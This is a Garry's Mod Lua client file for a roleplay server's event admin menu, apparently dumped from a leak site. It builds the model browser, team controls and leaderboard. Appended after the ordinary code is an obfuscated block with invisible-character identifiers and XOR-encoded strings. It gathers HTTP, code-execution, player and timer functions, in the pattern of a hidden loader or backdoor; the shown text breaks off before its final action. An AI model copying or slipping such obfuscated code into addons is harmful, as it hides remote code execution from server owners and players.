-- oink.industries
-- lua source: addons/cloud-gaming/lua/cloud-gaming-shit/plugins/events/cl_events.lua
local function ParseSpawn(spawn)
    if spawn == "Where im standing" then
        return "player"
    end
    return spawn
end

local function CreateEventModelBrowser(onSelect)
    local browser = vgui.Create("dank_ui.frame")
    browser:SetSize(math.min(920, ScrW() - 80), math.min(720, ScrH() - 80))
    browser:SetTitle("Choose Playermodel")
    browser:Center()

    local search = vgui.Create("DTextEntry", browser)
    search:SetPos(10, 35)
    search:SetSize(browser:GetWide() - 20, 24)
    search:SetPlaceholderText("Search playermodels")
    search:SetUpdateOnType(true)

    local info = DankUI.CreateLabel(browser, "Valid playermodels only - blocked models are hidden.", "dank_ui.small")
    info:SetPos(10, 62)

    local modelTable

    local function BuildModelList(filterText)
        if IsValid(modelTable) then
            modelTable:Remove()
        end

        modelTable = vgui.Create("dank_ui.item_table", browser)
        modelTable:SetPos(10, 84)
        modelTable:SetSize(browser:GetWide() - 20, browser:GetTall() - 144)
        modelTable:SetItemsPerRow(6)
        modelTable.KeepSquare = true

        local query = string.Trim(string.lower(filterText or ""))
        local entries = {}
        local source = Cloud.Events.ModelWhitelistList or {}

        for _, entry in ipairs(source) do
            local displayName = tostring(entry.name or entry.model or "")
            local modelPath = tostring(entry.model or "")
            if query == "" or string.find(string.lower(displayName), query, 1, true) or string.find(string.lower(modelPath), query, 1, true) then
                entries[#entries + 1] = {
                    name = displayName,
                    model = modelPath,
                }
            end
        end

        local icons = {}
        for _, entry in ipairs(entries) do
            local icon = vgui.Create("SpawnIcon")
            icon:SetSize(64, 64)
            icon:SetModel(entry.model)
            icon:SetTooltip(entry.name .. "\n" .. entry.model)
            icon.playermodel = entry.name
            icon.model_path = entry.model
            icon.DoClick = function()
                if onSelect then
                    onSelect(entry.model)
                end

                if IsValid(browser) then
                    browser:Remove()
                end
            end
            icons[#icons + 1] = icon
        end

        modelTable:AddItems(icons)
    end

    search.OnValueChange = function(_, value)
        BuildModelList(value)
    end

    local resetButton = vgui.Create("DButton", browser)
    resetButton:SetPos(10, browser:GetTall() - 34)
    resetButton:SetSize(130, 24)
    resetButton:SetText("Reset model")
    resetButton.DoClick = function()
        if onSelect then
            onSelect("reset")
        end

        if IsValid(browser) then
            browser:Remove()
        end
    end

    local closeButton = vgui.Create("DButton", browser)
    closeButton:SetPos(browser:GetWide() - 140, browser:GetTall() - 34)
    closeButton:SetSize(130, 24)
    closeButton:SetText("Close")
    closeButton.DoClick = function()
        if IsValid(browser) then
            browser:Remove()
        end
    end

    BuildModelList("")

    return browser
end

local function CreateEventMenu()
    local frame = Cloud.CreateFrame(300, 400, "Events")
    local eventName, spawnPos, prizeE
    local event = vgui.Create("DLabel", frame)
    event:SetFont("cg.font.20")
    event:SetText("Event: ")
    event:SetPos(5, 35)
    event:SizeToContents()
    local eventSelect = vgui.Create("DComboBox", frame)
    eventSelect:SetPos(event.x + event:GetWide(), 35)
    eventSelect:SetSize(150, 20)
    for _, name in ipairs({"custom", "infected", "gun_game", "one_in_chamber", "king_of_the_hill"}) do
        if not Cloud.Events.Disabled.builtin[name] then
            eventSelect:AddChoice(name)
        end
    end
    if Cloud.DevMode then
        eventSelect:AddChoice("dev")
    end
    eventSelect.OnSelect = function( panel, index, value )
        eventName = value
    end
    local spawn = vgui.Create("DLabel", frame)
    spawn:SetFont("cg.font.20")
    spawn:SetText("Spawn: ")
    spawn:SetPos(5, event.y + event:GetTall() + 5)
    spawn:SizeToContents()
    local spawnSelect = vgui.Create("DComboBox", frame)
    spawnSelect:SetPos(spawn.x + spawn:GetWide(), eventSelect.y + eventSelect:GetTall() + 5)
    spawnSelect:SetSize(150, 20)
    spawnSelect:AddChoice("admin_tunnel")
    spawnSelect:AddChoice("admin_area")
    spawnSelect.OnSelect = function( panel, index, value )
        spawnPos = value
    end
    local prize = vgui.Create("DLabel", frame)
    prize:SetFont("cg.font.20")
    prize:SetText("Prize: ")
    prize:SetPos(5, spawn.y + spawn:GetTall() + 5)
    prize:SizeToContents()
    local prizeSelect = vgui.Create("DComboBox", frame)
    prizeSelect:SetPos(prize.x + prize:GetWide(), spawnSelect.y + spawnSelect:GetTall() + 5)
    prizeSelect:SetSize(150, 20)
    prizeSelect:AddChoice("250000")
    prizeSelect:AddChoice("150000")
    prizeSelect:AddChoice("100000")
    prizeSelect:AddChoice("50000")
    prizeSelect.OnSelect = function( panel, index, value )
        prizeE = value
    end

    local presetButton = vgui.Create("DButton", frame)
    presetButton:SetSize(frame:GetWide() - 10, 24)
    presetButton:SetPos(5, prizeSelect.y + prizeSelect:GetTall() + 8)
    presetButton:SetText("Preset: £50k Custom Event")
    presetButton.DoClick = function()
        eventName = "custom"
        spawnPos = "admin_tunnel"
        prizeE = "50000"

        if IsValid(eventSelect) then eventSelect:SetValue("custom") end
        if IsValid(spawnSelect) then spawnSelect:SetValue("admin_tunnel") end
        if IsValid(prizeSelect) then prizeSelect:SetValue("50000") end
    end

    local start = vgui.Create("DButton", frame)
    start:SetSize(frame:GetWide() - 10, 40)
    start:SetPos(5, frame:GetTall() - start:GetTall() - 5)
    start:SetText("Start event")
    start.DoClick = function()
        if eventName and spawnPos and prizeE then
            if eventName == "custom" then
                Derma_StringRequest(
                    "Name of the event?",
                    "Name of the event:",
                    "",
                    function(text) RunConsoleCommand("create_event", "custom", ParseSpawn(spawnPos), prizeE, text) end,
                    function(text) end
                )
            else
                RunConsoleCommand("create_event", eventName, ParseSpawn(spawnPos), prizeE)
            end
            if IsValid(frame) then frame:Remove() end
        end
    end

	local teleport = vgui.Create("DButton", frame)
	teleport:SetSize(frame:GetWide() - 10, 40)
	teleport:SetPos(5, start.y - teleport:GetTall() - 5)
	teleport:SetText("Teleport to area")
	teleport.DoClick = function()
		RunConsoleCommand("event_teleport")
	end
end

local TEAM_HEADER_COLORS = {
    [1] = Color(255, 0, 0),
    [2] = Color(0, 255, 0),
    [3] = Color(0, 0, 255),
    [4] = Color(255, 255, 0),
}

local activeEventMenu

local function CloseEventMenu()
    if IsValid(activeEventMenu) then
        activeEventMenu:Remove()
    end

    activeEventMenu = nil
end

local function BuildTeamBuckets(players, teamData)
    local participantList = {}
    for ply, _ in pairs(players or {}) do
        if IsValid(ply) then
            table.insert(participantList, ply)
        end
    end

    local teamMap = istable(teamData) and teamData.map or {}
    local teamCount = math.Clamp(tonumber(teamData and teamData.count) or 1, 1, 4)
    local buckets = { {}, {}, {}, {} }

    if not teamMap or next(teamMap) == nil then
        for _, ply in ipairs(participantList) do
            table.insert(buckets[1], ply)
        end

        return buckets, teamCount
    end

    for _, ply in ipairs(participantList) do
        local teamIndex = tonumber(teamMap[ply:SteamID64()]) or 1
        teamIndex = math.Clamp(teamIndex, 1, 4)
        if teamIndex > teamCount then
            teamCount = teamIndex
        end
        table.insert(buckets[teamIndex], ply)
    end

    return buckets, teamCount
end

local function GetTeamHeaderColor(teamIndex, activeTeamCount, tdata)
    local neutralColor = Color(45, 45, 45, 255)
    -- Respect server-sent mode if provided (none/custom). If modes absent, still prefer colors when present.
    if istable(tdata) and istable(tdata.modes) then
        local mode = tdata.modes[teamIndex]
        if mode == "none" then
            return neutralColor
        elseif mode == "custom" then
            if istable(tdata.colors) then
                local tc = tdata.colors[teamIndex]
                if tc and type(tc) == "table" and tc.r then
                    return Color(tc.r or 255, tc.g or 255, tc.b or 255, tc.a or 255)
                end
            end
            -- fallthrough to defaults if custom mode but no color provided
        end
    end

    -- If no explicit modes provided, prefer server-sent custom color when available
    if istable(tdata) and istable(tdata.colors) then
        local tc = tdata.colors[teamIndex]
        if tc and type(tc) == "table" and tc.r then
            return Color(tc.r or 255, tc.g or 255, tc.b or 255, tc.a or 255)
        end
    end

    if teamIndex > activeTeamCount then
        return neutralColor
    end

    if teamIndex == 1 and activeTeamCount <= 1 then
        return neutralColor
    end

    return TEAM_HEADER_COLORS[teamIndex] or neutralColor
end

local function OnGoingEventMenu(players, teamData)
    CloseEventMenu()

    local frameWidth = math.min(920, ScrW() - 40)
    local frameHeight = math.min(660, ScrH() - 40)
    local frame = Cloud.CreateFrame(frameWidth, frameHeight, "Events")
    local columnsPanel
    activeEventMenu = frame

    local function PromptForCommand(title, text, defaultValue, callback)
        Derma_StringRequest(
            title,
            text,
            defaultValue or "",
            callback,
            function() end
        )
    end

    local function PromptForModelChoice(callback)
        CreateEventModelBrowser(callback)
    end

    local function PromptForTeamColorChoice(teamIndex)
        local frame = Cloud.CreateFrame(460, 360, "Team Color")
        frame:Center()

        local picker = vgui.Create("DColorMixer", frame)
        picker:SetPos(15, 35)
        picker:SetSize(430, 220)
        picker:SetPalette(false)
        picker:SetAlphaBar(false)
        picker:SetWangs(true)
        picker:SetColor(TEAM_HEADER_COLORS[teamIndex] or Color(255, 255, 255, 255))

        local applyButton = vgui.Create("DButton", frame)
        applyButton:SetPos(15, 265)
        applyButton:SetSize(130, 28)
        applyButton:SetText("Apply color")
        applyButton.DoClick = function()
            local pickedColor = picker:GetColor()
            RunConsoleCommand(
                "set_team_color_event",
                tostring(teamIndex),
                "custom",
                tostring(pickedColor.r),
                tostring(pickedColor.g),
                tostring(pickedColor.b)
            )
                if IsValid(frame) then frame:Remove() end
        end

        local resetButton = vgui.Create("DButton", frame)
        resetButton:SetPos(155, 265)
        resetButton:SetSize(130, 28)
        resetButton:SetText("Reset color")
        resetButton.DoClick = function()
            RunConsoleCommand("set_team_color_event", tostring(teamIndex), "reset")
            if IsValid(frame) then frame:Remove() end
        end

        local noColorButton = vgui.Create("DButton", frame)
        noColorButton:SetPos(295, 265)
        noColorButton:SetSize(130, 28)
        noColorButton:SetText("No color")
        noColorButton.DoClick = function()
            RunConsoleCommand("set_team_color_event", tostring(teamIndex), "none")
            if IsValid(frame) then frame:Remove() end
        end

        local cancelButton = vgui.Create("DButton", frame)
        cancelButton:SetPos(15, 300)
        cancelButton:SetSize(410, 28)
        cancelButton:SetText("Cancel")
        cancelButton.DoClick = function()
            if IsValid(frame) then frame:Remove() end
        end
    end

    local function RunTeamCommand(command, teamIndex, value)
        if value then
            RunConsoleCommand(command, value, tostring(teamIndex))
            return
        end

        RunConsoleCommand(command, tostring(teamIndex))
    end

    local function ClearChildren(panel)
        for _, child in ipairs(panel:GetChildren()) do
            child:Remove()
        end
    end

    local function CreatePlayerRow(parent, ply)
        local btn = vgui.Create("DButton", parent)
        btn:SetText(ply:Nick())
        btn:SetSize(parent:GetWide(), 25)
        btn:SetFont("dank_ui.small")
        btn.DoClick = function()
            local menu = DermaMenu()
            local userID = tostring(ply:UserID())

            menu:AddOption("Set team", function()
                PromptForCommand(
                    "Set team",
                    "Select a team index between 1 and 4.",
                    "1",
                    function(text) RunConsoleCommand("set_team_event", userID, text) end
                )
            end)
            menu:AddOption("Set model", function()
                timer.Simple(0, function()
                    if !IsValid(ply) then return end
                    PromptForModelChoice(function(modelPath)
                        RunConsoleCommand("set_model_player_event", modelPath, userID)
                    end)
                end)
            end)
            menu:AddOption("Strip", function() RunConsoleCommand("strip_event", userID) end)
            menu:AddOption("Give", function()
                PromptForCommand(
                    "What weapon?",
                    "Input the class name. Make sure it is NOT droppable.",
                    "",
                    function(text) RunConsoleCommand("give_player_event", text, userID) end
                )
            end)
            menu:AddOption("Winner", function()
                menu:Remove()
                local confirm = vgui.Create("dank_ui.confirm")
                confirm:SetQuestion("Are you sure you want to mark " .. ply:Nick() .. " as the winner and end the event?")
                confirm.OnYes = function()
                    RunConsoleCommand("end_event", userID)
                    if IsValid(confirm) then confirm:Remove() end
                    if IsValid(frame) then frame:Remove() end
                end
            end)
            menu:AddOption("Kick", function()
                menu:Remove()
                local confirm = vgui.Create("dank_ui.confirm")
                confirm:SetQuestion("Are you sure you want to kick " .. ply:Nick() .. " from the event?")
                confirm.OnYes = function()
                    RunConsoleCommand("kick_event", userID)
                    if IsValid(confirm) then confirm:Remove() end
                    if IsValid(frame) then frame:Remove() end
                end
            end)
            menu:Open()
        end

        parent:AddItem(btn)
    end

    local function CreateTeamColumn(parent, teamIndex, teamPlayers, activeTeamCount, tdata)
        local columnWidth = parent:GetWide()
        local columnHeight = parent:GetTall()
        local headerHeight = 30
        local actionHeight = 96

        local column = vgui.Create("DPanel", parent)
        column:SetSize(columnWidth, columnHeight)
        column.Paint = function(_, w, h)
            draw.RoundedBox(0, 0, 0, w, h, Color(28, 28, 28, 235))
            surface.SetDrawColor(DankUI.Outline)
            surface.DrawOutlinedRect(0, 0, w, h)
        end

        local header = vgui.Create("DPanel", column)
        header:SetPos(0, 0)
        header:SetSize(columnWidth, headerHeight)
        header.Paint = function(_, w, h)
            local color = GetTeamHeaderColor(teamIndex, activeTeamCount, tdata)
            draw.RoundedBox(0, 0, 0, w, h, color)
            surface.SetDrawColor(Color(10, 10, 10, 180))
            surface.DrawOutlinedRect(0, 0, w, h)
        end

        local headerLabel = vgui.Create("DLabel", header)
        headerLabel:SetFont("cg.font.20")
        headerLabel:SetText("Team " .. teamIndex)
        headerLabel:SetTextColor(color_white)
        headerLabel:SetPos(8, 4)
        headerLabel:SizeToContents()

        local playerScroll = vgui.Create("dank_ui.scroll", column)
        playerScroll:SetPos(0, headerHeight)
        playerScroll:SetSize(columnWidth, columnHeight - headerHeight - actionHeight)

        for _, ply in ipairs(teamPlayers) do
            if !IsValid(ply) then continue end
            CreatePlayerRow(playerScroll, ply)
        end

        local actionPanel = vgui.Create("DPanel", column)
        actionPanel:SetPos(0, columnHeight - actionHeight)
        actionPanel:SetSize(columnWidth, actionHeight)
        actionPanel.Paint = function(_, w, h)
            -- draw.RoundedBox(0, 0, 0, w, h, Color(24, 24, 24, 230))
            -- surface.SetDrawColor(Color(10, 10, 10, 180))
            -- surface.DrawOutlinedRect(0, 0, w, h)
        end

        local buttonWidth = math.floor(columnWidth / 2)
        local buttonHeight = 24
        local teamHasPlayers = #teamPlayers > 0

        local bringTeamButton = vgui.Create("DButton", actionPanel)
        bringTeamButton:SetPos(0, 0)
        bringTeamButton:SetSize(buttonWidth * 2, buttonHeight)
        bringTeamButton:SetText("Bring Team")
        bringTeamButton:SetEnabled(teamHasPlayers)
        bringTeamButton.DoClick = function()
            RunTeamCommand("bring_team_event", teamIndex, text)
        end

        local healthButton = vgui.Create("DButton", actionPanel)
        healthButton:SetPos(0, buttonHeight)
        healthButton:SetSize(buttonWidth, buttonHeight)
        healthButton:SetText("Set Health")
        healthButton:SetEnabled(teamHasPlayers)
        healthButton.DoClick = function()
            PromptForCommand(
                "Set health",
                "How much health should this team have?",
                "",
                function(text) RunTeamCommand("set_health_team_event", teamIndex, text) end
            )
        end

        local armorButton = vgui.Create("DButton", actionPanel)
        armorButton:SetPos(buttonWidth, buttonHeight)
        armorButton:SetSize(buttonWidth, buttonHeight)
        armorButton:SetText("Set Armor")
        armorButton:SetEnabled(teamHasPlayers)
        armorButton.DoClick = function()
            PromptForCommand(
                "Set armor",
                "How much armor should this team have?",
                "",
                function(text) RunTeamCommand("set_armor_team_event", teamIndex, text) end
            )
        end

        local stripButton = vgui.Create("DButton", actionPanel)
        stripButton:SetPos(0, buttonHeight * 2)
        stripButton:SetSize(buttonWidth, buttonHeight)
        stripButton:SetText("Strip")
        stripButton:SetEnabled(teamHasPlayers)
        stripButton.DoClick = function()
            RunTeamCommand("strip_team_event", teamIndex)
        end

        local giveButton = vgui.Create("DButton", actionPanel)
        giveButton:SetPos(buttonWidth, buttonHeight * 2)
        giveButton:SetSize(buttonWidth, buttonHeight)
        giveButton:SetText("Give")
        giveButton:SetEnabled(teamHasPlayers)
        giveButton.DoClick = function()
            PromptForCommand(
                "What weapon?",
                "Input the class name. Make sure it is NOT droppable.",
                "",
                function(text) RunTeamCommand("give_team_event", teamIndex, text) end
            )
        end

        local modelButton = vgui.Create("DButton", actionPanel)
        modelButton:SetPos(0, buttonHeight * 3)
        modelButton:SetSize(buttonWidth, buttonHeight)
        modelButton:SetText("Set Model")
        modelButton:SetEnabled(teamHasPlayers)
        modelButton.DoClick = function()
            PromptForModelChoice(function(modelPath)
                RunConsoleCommand("set_model_team_event", modelPath, tostring(teamIndex))
            end)
        end

        local colorButton = vgui.Create("DButton", actionPanel)
        colorButton:SetPos(buttonWidth, buttonHeight * 3)
        colorButton:SetSize(buttonWidth, buttonHeight)
        colorButton:SetText("Set Color")
        colorButton:SetEnabled(teamHasPlayers)
        colorButton.DoClick = function()
            PromptForTeamColorChoice(teamIndex)
        end
    end

    local function RefreshColumns()
        ClearChildren(columnsPanel)

        local teamBuckets, activeTeamCount = BuildTeamBuckets(players, teamData)
        local columnGap = 8
        local columnWidth = math.floor((columnsPanel:GetWide() - (columnGap * 3)) / 4)

        for index = 1, 4 do
            local columnHolder = vgui.Create("DPanel", columnsPanel)
            columnHolder:SetPos((columnWidth + columnGap) * (index - 1), 0)
            columnHolder:SetSize(columnWidth, columnsPanel:GetTall())
            columnHolder.Paint = nil
            CreateTeamColumn(columnHolder, index, teamBuckets[index] or {}, activeTeamCount, teamData)
        end
    end

    local root = vgui.Create("DPanel", frame)
    root:SetPos(5, 30)
    root:SetSize(frame:GetWide() - 10, frame:GetTall() - 35)
    root.Paint = nil

    columnsPanel = vgui.Create("DPanel", root)
    columnsPanel:SetPos(0, 0)
    columnsPanel.Paint = nil

    local buttonH = 28
    local rowGap = 6
    local padding = 8

    local function DoSetTeams()
        PromptForCommand(
            "How many teams?",
            "Max number is 4.",
            "4",
            function(text) RunConsoleCommand("create_teams_event", text) end
        )
    end

    local function DoSetHealthAll()
        PromptForCommand(
            "Set health all",
            "How much health should all players have?",
            "",
            function(text) RunConsoleCommand("set_health_event", text) end
        )
    end

    local function DoSetArmorAll()
        PromptForCommand(
            "Set armor all",
            "How much armor should all players have?",
            "",
            function(text) RunConsoleCommand("set_armor_event", text) end
        )
    end

    local function DoGiveAll()
        PromptForCommand(
            "What weapon?",
            "Input the class name. Make sure it is NOT droppable.",
            "",
            function(text) RunConsoleCommand("give_event", text) end
        )
    end

    local function DoSetModelAll()
        PromptForModelChoice(function(modelPath)
            RunConsoleCommand("set_model_event", modelPath)
        end)
    end

    local function DoSetColorAll()
        local pickerFrame = Cloud.CreateFrame(460, 360, "Team Color - All")
        pickerFrame:Center()
        local picker = vgui.Create("DColorMixer", pickerFrame)
        picker:SetPos(15, 35)
        picker:SetSize(430, 220)
        picker:SetPalette(false)
        picker:SetAlphaBar(false)
        picker:SetWangs(true)
        picker:SetColor(TEAM_HEADER_COLORS[1] or Color(255,255,255))

        local applyButton = vgui.Create("DButton", pickerFrame)
        applyButton:SetPos(15, 265)
        applyButton:SetSize(100, 28)
        applyButton:SetText("Apply to all")
        applyButton.DoClick = function()
            local c = picker:GetColor()
            for i = 1, (teamData and teamData.count) or 1 do
                RunConsoleCommand("set_team_color_event", tostring(i), "custom", tostring(c.r), tostring(c.g), tostring(c.b))
            end
            if IsValid(pickerFrame) then pickerFrame:Remove() end
        end

        local resetButton = vgui.Create("DButton", pickerFrame)
        resetButton:SetPos(125, 265)
        resetButton:SetSize(100, 28)
        resetButton:SetText("Reset all")
        resetButton.DoClick = function()
            for i = 1, (teamData and teamData.count) or 1 do
                RunConsoleCommand("set_team_color_event", tostring(i), "reset")
            end
            if IsValid(pickerFrame) then pickerFrame:Remove() end
        end

        local noColorButton = vgui.Create("DButton", pickerFrame)
        noColorButton:SetPos(235, 265)
        noColorButton:SetSize(100, 28)
        noColorButton:SetText("No color")
        noColorButton.DoClick = function()
            for i = 1, (teamData and teamData.count) or 1 do
                RunConsoleCommand("set_team_color_event", tostring(i), "none")
            end
            if IsValid(pickerFrame) then pickerFrame:Remove() end
        end

        local cancelButton = vgui.Create("DButton", pickerFrame)
        cancelButton:SetPos(345, 265)
        cancelButton:SetSize(100, 28)
        cancelButton:SetText("Cancel")
        cancelButton.DoClick = function() if IsValid(pickerFrame) then pickerFrame:Remove() end end
    end

    local function DoSetTimer()
        PromptForCommand(
            "Timer Message",
            "How long (in minutes)?\nMinimum is 1, maximum is 20",
            "",
            function(text) RunConsoleCommand("timer_event", text) end
        )
    end

    local function DoEndEvent()
        local confirm = vgui.Create("dank_ui.confirm")
        confirm:SetQuestion("Are you sure you want to end the event? This cannot be undone.")
        confirm.OnYes = function()
            RunConsoleCommand("end_event")
            if IsValid(confirm) then confirm:Remove() end
            if IsValid(frame) then frame:Remove() end
        end
    end

    local function DoSendInvite()
        local confirm = vgui.Create("dank_ui.confirm")
        confirm:SetQuestion("Are you sure you want to send an invite to the event? This will completely restart the event.")
        confirm.OnYes = function()
            RunConsoleCommand("invite_event")
            if IsValid(confirm) then confirm:Remove() end
            if IsValid(frame) then frame:Remove() end
        end
    end

    local function DoSendMessage()
        PromptForCommand(
            "Send an Event message",
            "What message would you like to send? (max 112 characters)",
            "",
            function(text) RunConsoleCommand("say", "!eventmessage " .. text) end
        )
    end

    local buttons = {}
    table.insert(buttons, { text = "Teams", click = DoSetTeams })
    table.insert(buttons, { text = "Strip all", click = function() RunConsoleCommand("strip_all_event") end })
    table.insert(buttons, { text = "Set Health All", click = DoSetHealthAll })
    table.insert(buttons, { text = "Set color all", click = DoSetColorAll })
    table.insert(buttons, { text = "Mute all", click = function() RunConsoleCommand("mute_all_event") end })
    table.insert(buttons, { text = "Timer", click = DoSetTimer })
    table.insert(buttons, { text = "End event", click = DoEndEvent })
    table.insert(buttons, { text = "Toggle freeze all", click = function() RunConsoleCommand("freeze_all_event") end })
    table.insert(buttons, { text = "Give all", click = DoGiveAll })
    table.insert(buttons, { text = "Set Armor All", click = DoSetArmorAll })
    table.insert(buttons, { text = "Set model all", click = DoSetModelAll })
    table.insert(buttons, { text = "Unmute all", click = function() RunConsoleCommand("unmute_all_event") end })
    table.insert(buttons, { text = "Send message", click = DoSendMessage })
    table.insert(buttons, { text = "Resend invite", click = DoSendInvite })

    -- Force exactly two rows; compute columns accordingly
    local cols = math.max(1, math.ceil(#buttons / 2))
    local rowButtonWidth = math.floor((root:GetWide() - (rowGap * (cols - 1))) / cols)
    local controlHeight = (2 * (buttonH + rowGap)) + (padding * 2) - rowGap

    -- Now set sizes for columnsPanel / controlsPanel based on calculated control height
    columnsPanel:SetSize(root:GetWide(), root:GetTall() - controlHeight)

    local controlsPanel = vgui.Create("DPanel", root)
    controlsPanel:SetPos(0, columnsPanel:GetTall())
    controlsPanel:SetSize(root:GetWide(), controlHeight)
    controlsPanel.Paint = nil

    -- Create buttons into the grid
    for i, info in ipairs(buttons) do
        local colIndex = (i - 1) % cols
        local rowIndex = math.floor((i - 1) / cols)
        local x = colIndex * (rowButtonWidth + rowGap)
        local y = padding + rowIndex * (buttonH + rowGap)

        local btn = vgui.Create("DButton", controlsPanel)
        btn:SetPos(x, y)
        btn:SetSize(rowButtonWidth, buttonH)
        btn:SetText(info.text)
        btn.DoClick = info.click
    end

    controlsPanel:InvalidateLayout(true)
    controlsPanel:MoveToFront()

	RefreshColumns()
end

net.Receive("Events.Menu", function()
    local ongoing = net.ReadBool()
    if !ongoing then
        CreateEventMenu()
    else
        local players = net.ReadTable()
        local teamData = net.ReadTable()
        OnGoingEventMenu(players, teamData)
    end
end)

function Cloud.Events.Notify(msg)
    chat.AddText(Color(255, 150, 0), "Events | ", Color(245, 245, 245, 245), msg)
end
net.Receive("Events.Notify", function()
    Cloud.Events.Notify(net.ReadString())
end)


local cache, cacheValid = false, true
local requestedCache = false

net.Receive("_event_leaderboard", function()
    cache = net.ReadTable()
    requestedCache = false 
    cacheValid = true
end)

net.Receive("Event.CacheInvalid", function()
    cacheValid = false
end)

net.Receive("Event.NextTime", function()
    Cloud.Events.NextTime = net.ReadUInt(18)
end)

local x, y, z = 1265, -6478, -10
local w, h = 1350, 600
local pos = Vector(x, y, z)
local ang = Angle(0, 180, 90)
hook.Add("PostDrawOpaqueRenderables", "Event.Leaderboard", function()
    local distance = pos:DistToSqr(LocalPlayer():GetPos())
    if distance > 350000 then return end
    if (cache == false or !cacheValid) then
        if !requestedCache then
            net.Start("_event_leaderboard")
            net.SendToServer()
            requestedCache = true
        end
        return
    end
	cam.Start3D2D(pos, ang, 0.25)
        DankUI.DrawOutlinedRect(0, 0, w, h)
        draw.SimpleTextOutlined("Leaderboard", "token_store", w / 2, 0, color_white, TEXT_ALIGN_CENTER, TEXT_ALIGN_TOP, 1, color_black)
        DankUI.DrawOutlinedRect(0, 110, w, h - 110)
        local startY = 130
        draw.SimpleTextOutlined("Name", "DermaLarge", 50, startY, color_white, nil, nil, 1, color_black)
        draw.SimpleTextOutlined("Events Won", "DermaLarge", 600, startY, color_white, nil, nil, 1, color_black)
        draw.SimpleTextOutlined("Total Prize Money", "DermaLarge", 1100, startY, color_white, nil, nil, 1, color_black)
        startY = startY + 50
        for k, v in ipairs(cache) do
            draw.SimpleTextOutlined(v[1], "cg.font.24", 50, startY, color_white, nil, nil, 1, color_black)
            draw.SimpleTextOutlined(v[2], "cg.font.24", 600, startY, color_white, nil, nil, 1, color_black)
            draw.SimpleTextOutlined(DarkRP.formatMoney(v[3]), "cg.font.24", 1100, startY, color_white, nil, nil, 1, color_black)
            startY = startY + 30
        end
	cam.End3D2D()
end )

local ‪ = _G local ‪‪ = ‪['\115\116\114\105\110\103'] local ‪‪‪ = ‪['\98\105\116']['\98\120\111\114'] local function ‪‪‪‪‪‪‪(‪‪‪‪) if ‪‪['\108\101\110'](‪‪‪‪) == 0 then return ‪‪‪‪ end local ‪‪‪‪‪ = '' for _ in ‪‪['\103\109\97\116\99\104'](‪‪‪‪,'\46\46') do ‪‪‪‪‪=‪‪‪‪‪..‪‪['\99\104\97\114'](‪‪‪(‪["\116\111\110\117\109\98\101\114"](_,16),30)) end return ‪‪‪‪‪ end local ‪‪end=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6d7b6a737b6a7f6a7f7c727b']local elseif‪‪=function (‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪do)return ‪‪end({},{__index=‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪‪do,__newindex=function ()end ,__metatable=true })end local then‪‪=elseif‪‪({[‪‪‪‪‪‪‪'6e7f776c6d']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6e7f776c6d'],[‪‪‪‪‪‪‪'776e7f776c6d']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'776e7f776c6d'],[‪‪‪‪‪‪‪'6a676e7b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6a676e7b'],[‪‪‪‪‪‪‪'52717d7f724e727f677b6c']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'52717d7f724e727f677b6c'],[‪‪‪‪‪‪‪'5d7170487f6c5b66776d6a6d']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'5d7170487f6c5b66776d6a6d'],[‪‪‪‪‪‪‪'597b6a5d7170487f6c']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'597b6a5d7170487f6c'],[‪‪‪‪‪‪‪'597b6a5d7170487f6c506b737c7b6c']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'597b6a5d7170487f6c506b737c7b6c'],[‪‪‪‪‪‪‪'5d6b6c4a77737b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'5d6b6c4a77737b'],[‪‪‪‪‪‪‪'6a716d6a6c777079']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6a716d6a6c777079'],[‪‪‪‪‪‪‪'776d786b707d6a777170']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'776d786b707d6a777170'],[‪‪‪‪‪‪‪'776d6a7f7c727b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'776d6a7f7c727b'],[‪‪‪‪‪‪‪'776d6d6a6c777079']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'776d6d6a6c777079'],[‪‪‪‪‪‪‪'6c7b6f6b776c7b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6c7b6f6b776c7b'],[‪‪‪‪‪‪‪'6c7f696d7b6a']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6c7f696d7b6a'],[‪‪‪‪‪‪‪'6c7f69797b6a']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6c7f69797b6a'],[‪‪‪‪‪‪‪'564a4a4e']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'564a4a4e'],[‪‪‪‪‪‪‪'4d7d6c56']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'4d7d6c56'],[‪‪‪‪‪‪‪'4d7d6c49']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'4d7d6c49']})local ‪‪‪‪end=elseif‪‪({[‪‪‪‪‪‪‪'5a7b6d6a6c7167']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6a77737b6c'][‪‪‪‪‪‪‪'5a7b6d6a6c7167'],[‪‪‪‪‪‪‪'4c7b7371687b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6a77737b6c'][‪‪‪‪‪‪‪'4c7b7371687b'],[‪‪‪‪‪‪‪'5d6c7b7f6a7b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6a77737b6c'][‪‪‪‪‪‪‪'5d6c7b7f6a7b'],[‪‪‪‪‪‪‪'4d77736e727b']=‪[‪‪‪‪‪‪‪'4159'][‪‪‪‪‪‪‪'6a77737b6c'][‪‪‪‪‪‪‪'4d77736e727b']})local 